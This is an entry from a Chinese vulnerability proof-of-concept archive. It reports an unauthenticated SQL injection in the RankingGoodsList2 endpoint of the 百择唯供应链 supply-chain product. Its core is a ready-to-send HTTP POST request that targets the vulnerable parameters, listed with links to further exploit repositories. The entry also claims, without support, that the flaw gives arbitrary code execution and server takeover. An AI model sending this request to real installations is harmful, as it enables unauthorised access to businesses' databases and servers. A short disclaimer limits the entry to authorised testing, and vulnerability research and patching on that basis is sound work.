---
title: 百择唯供应链存在RankingGoodsList2存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 百择唯供应链
published: '2024-12-12'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8580.html
biupoc_url: https://poc.biu.life/ti/2TkYfcRuxLX-bLSk5Zch0JVIbCOj-YG3bPN648W1YLuHEYmfOMRR5uw6NMA2oQI63z37Gq2xub2ieBU3ETzq0dxW8ViHVpySP_19U8r463dq9xRq_L0
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%99%BE%E6%8B%A9%E5%94%AF%E4%BE%9B%E5%BA%94%E9%93%BE/%E7%99%BE%E6%8B%A9%E5%94%AF%E4%BE%9B%E5%BA%94%E9%93%BE%E5%AD%98%E5%9C%A8RankingGoodsList2%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-8580.html
- https://blog.csdn.net/xc_214/article/details/143908737
- https://cn-sec.com/archives/3451098.html
- https://cn-sec.com/archives/4680911.html
- https://cn-sec.com/archives/3409108.html
- https://cn-sec.com/archives/3443615.html
- https://github.com/Nriver/wy876-POC
---

# 百择唯供应链存在RankingGoodsList2存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2TkYfcRuxLX-bLSk5Zch0JVIbCOj-YG3bPN648W1YLuHEYmfOMRR5uw6NMA2oQI63z37Gq2xub2ieBU3ETzq0dxW8ViHVpySP_19U8r463dq9xRq_L0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：百择唯供应链
- **收录日期**：2024-12-12
- **PoC 状态**：Public

## 描述

百择唯供应链可能是一套旨在帮助企业管理其供应链流程的软件解决方案。百择唯供应链存在RankingGoodsList2SQL注入漏洞，未经身份验证的攻击者通过漏洞，执行任意代码从而获取到服务器权限。

## PoC

```http
POST /Goods/RankingGoodsList2 HTTP/1.1
Host: 
Content-Length: 99
Accept: */*
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.6422.60 Safari/537.36
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive

goodsTypeList%5B%5D=090501&goodsSortType=Recommend&ColumnName=%E5%90%8C%E7%B1%BB%E6%8E%A8%E8%8D%90
```

独立文件：[`pocs/2024/2024_百择唯供应链存在rankinggoodslist2存在sql注入漏洞.http`](../../pocs/2024/2024_百择唯供应链存在rankinggoodslist2存在sql注入漏洞.http)


## 参考链接

- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%99%BE%E6%8B%A9%E5%94%AF%E4%BE%9B%E5%BA%94%E9%93%BE/%E7%99%BE%E6%8B%A9%E5%94%AF%E4%BE%9B%E5%BA%94%E9%93%BE%E5%AD%98%E5%9C%A8RankingGoodsList2%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-8580.html
- https://blog.csdn.net/xc_214/article/details/143908737
- https://cn-sec.com/archives/3451098.html
- https://cn-sec.com/archives/4680911.html
- https://cn-sec.com/archives/3409108.html
- https://cn-sec.com/archives/3443615.html
- https://github.com/Nriver/wy876-POC
